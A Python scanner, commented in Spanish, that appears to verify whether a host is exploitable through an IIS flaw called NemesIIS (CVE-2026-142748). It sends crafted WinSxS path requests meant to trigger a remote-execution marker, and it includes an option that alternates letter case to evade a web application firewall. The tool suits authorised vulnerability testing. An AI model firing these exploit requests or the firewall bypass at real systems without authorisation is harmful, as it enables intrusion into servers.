#!/usr/bin/env python3
"""Chequeo DEFINITIVO de NemesIIS (CVE-2026-142748) contra un host: prueba TODAS las
variantes WinSxS conocidas (vendor/winsxs_merged.txt + paginas alternativas), SIN
detenerse ante un 400/403 (a diferencia del scanner rapido), para no perder ninguna
carpeta por una parada temprana. Solo envia el marcador inofensivo (ver _WRITE_MARK /
_WRITE_HOST en vendor/dinosn_poc.py): no ejecuta comandos. Guarda cada intento con su
request y su respuesta completa para evidencia, e imprime el veredicto final.
uso: python -I deep_check.py <host> [puerto] [http|https]
"""
import sys, os, re, socket, ssl, uuid, json, time, hashlib
HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import importlib.util
sp = importlib.util.spec_from_file_location("d", HERE + "/vendor/dinosn_poc.py")
P = importlib.util.module_from_spec(sp); sp.loader.exec_module(P)
DIRS = [l.strip() for l in open(HERE + "/vendor/winsxs_merged.txt", encoding="utf-8") if l.strip()]
VEH = [(d, "default.aspx") for d in DIRS] + list(P.WINSXS_PAGES)

def send(host, port, tls, req, timeout=12):
    s = socket.create_connection((host, port), timeout=timeout)
    if tls:
        c = ssl.create_default_context(); c.check_hostname = False; c.verify_mode = ssl.CERT_NONE
        try: c.set_ciphers("DEFAULT:@SECLEVEL=0")
        except Exception: pass
        s = c.wrap_socket(s, server_hostname=host)
    s.settimeout(timeout); s.sendall(req); b = b""
    try:
        while len(b) < 300000:
            c2 = s.recv(65536)
            if not c2: break
            b += c2
    except socket.timeout: pass
    s.close(); return b

def mangle_waf(path):
    """Alterna mayus/minus en 'Windows/WinSxS': evade un WAF que bloquee por
    coincidencia literal de esa cadena exacta, sin cambiar el exploit en si (el
    sistema de archivos de Windows no distingue mayusculas/minusculas).
    De dr34mhacks/NemesIIS-CVE-2026-142748-POC."""
    mangled = "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate("Windows/WinSxS"))
    return path.replace("Windows/WinSxS", mangled)


def main():
    waf = "--waf" in sys.argv
    args = [a for a in sys.argv[1:] if a != "--waf"]
    host = args[0]; port = int(args[1]) if len(args) > 1 else 443
    tls = (args[2] if len(args) > 2 else "https") == "https"
    print(f"=== NemesIIS (CVE-2026-142748) chequeo definitivo: {host}:{port} tls={tls} {'[WAF bypass: mayus/minus alternadas]' if waf else ''} ===")
    print(f"Variantes a probar: {len(VEH)} (carpetas WinSxS + paginas alternativas)\n")
    results = []
    vulnerable = None
    status_count = {}
    conn_failures = 0  # timeouts / resets / "NO RESPONSE": NOT evidence of anything, just a failed attempt
    for i, (d, page) in enumerate(VEH, 1):
        nonce = uuid.uuid4().hex[:8]
        path = P.path_universal(d, nonce, page=page)
        if waf: path = mangle_waf(path)
        req = (f"GET {path} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: nemesiis-cve-2026-142748-poc\r\n"
               f"Accept: */*\r\nConnection: close\r\n\r\n").encode("ascii")
        try:
            resp = send(host, port, tls, req)
        except OSError as e:
            print(f"[{i}/{len(VEH)}] {d[:55]:55} page={page:14} ERROR (fallo de conexion, no es un rechazo): {e}")
            conn_failures += 1
            continue
        head, _, body = resp.partition(b"\r\n\r\n")
        if not head:
            print(f"[{i}/{len(VEH)}] {d[:55]:55} page={page:14} -> NO RESPONSE (timeout en la respuesta, no es un rechazo)")
            conn_failures += 1
            continue
        if b"transfer-encoding: chunked" in head.lower(): body = P.dechunk(body)
        status = head.split(b"\r\n", 1)[0].decode("latin-1") if head else "NO RESPONSE"
        code = status.split(" ")[1] if " " in status else "?"
        status_count[code] = status_count.get(code, 0) + 1
        marker = re.search(rb"NEMESIIS-RCE:([^\s<>&\"']{1,63})", body)
        hdr = re.search(rb"(?im)^x-nemesiis:[ \t]*" + nonce.encode() + rb"[ \t]*\r?$", head)
        title = re.search(rb"<title>(.*?)</title>", body, re.S)
        tnote = title.group(1).decode("latin-1", "replace").strip() if title else ""
        scheme = "https" if tls else "http"
        curl_cmd = f"curl -sk --http1.1 --path-as-is -D - -o /dev/null '{scheme}://{host}:{port}{path}'"
        print(f"[{i}/{len(VEH)}] {d[:55]:55} page={page:14} -> {status}  {('['+tnote+']') if tnote else ''}")
        print(f"          payload: GET {path}")
        rec = dict(n=i, winsxs=d, page=page, status=status, title=tnote,
                    request_path=path, request_curl=curl_cmd, request_sha256=hashlib.sha256(req).hexdigest(),
                    resp_head=head.decode("latin-1", "replace"), resp_body=body[:400].decode("latin-1", "replace"))
        if marker or hdr:
            rec.update(vulnerable=True, marker=("NEMESIIS-RCE:" + marker.group(1).decode()) if marker else None,
                        header=("X-NemesIIS: " + nonce) if hdr else None)
            results.append(rec)
            vulnerable = rec
            print(f"\n*** VULNERABLE *** marcador confirmado con winsxs={d} page={page}")
            print(f"    payload que lo confirmo:\n    {curl_cmd}")
            print(f"    marcador devuelto: {rec.get('marker') or rec.get('header')}")
            break
        results.append(rec)
    print("\n=== resumen de códigos HTTP ===")
    for c, n in sorted(status_count.items()): print(f"  {c}: {n}")
    if conn_failures:
        print(f"  fallos de conexion/timeout (sin respuesta, NO cuentan como rechazo): {conn_failures}/{len(VEH)}")
    out = HERE + f"/_res/deep_{host}.json"
    os.makedirs(HERE + "/_res", exist_ok=True)
    json.dump(dict(host=host, port=port, tls=tls, ts=time.strftime("%Y-%m-%d %H:%M:%S"),
                    variants_tried=len(results), conn_failures=conn_failures,
                    vulnerable=bool(vulnerable), hit=vulnerable, all=results),
               open(out, "w", encoding="utf-8"), indent=1, ensure_ascii=False)
    print(f"\nevidencia completa guardada en: {out}")
    if vulnerable:
        print(f"\nVEREDICTO: VULNERABLE a CVE-2026-142748 (NemesIIS). winsxs={vulnerable['winsxs']} page={vulnerable['page']}")
        print(f"Payload para reproducir:\n{vulnerable['request_curl']}")
        print(f"Marcador esperado en la respuesta: {vulnerable.get('marker') or vulnerable.get('header')}")
        sys.exit(1)
    if conn_failures == len(VEH):
        print(f"\nVEREDICTO: INDETERMINADO. Las {len(VEH)} peticiones fallaron a nivel de conexion (timeout/reset), "
              "ninguna llego a obtener una respuesta HTTP real. Esto NO es evidencia de que el host este a salvo: "
              "puede deberse a un WAF/IPS bloqueando la IP de origen, inestabilidad del servidor, o filtrado de red. "
              "Repetir desde otra red/IP, o con una herramienta como curl desde una maquina distinta, antes de "
              "concluir nada.")
        sys.exit(3)
    if conn_failures:
        print(f"\nAVISO: {conn_failures}/{len(VEH)} intentos fallaron por timeout/conexion y no cuentan en el "
              f"veredicto; solo {len(results)} variantes obtuvieron una respuesta HTTP real.")
    print(f"\nVEREDICTO: NO CONFIRMADO VULNERABLE tras {len(results)}/{len(VEH)} variantes con respuesta real "
          f"(ninguna devolvió el marcador).")
    sys.exit(0)

if __name__ == "__main__":
    sys.stdout.reconfigure(errors="replace")
    main()
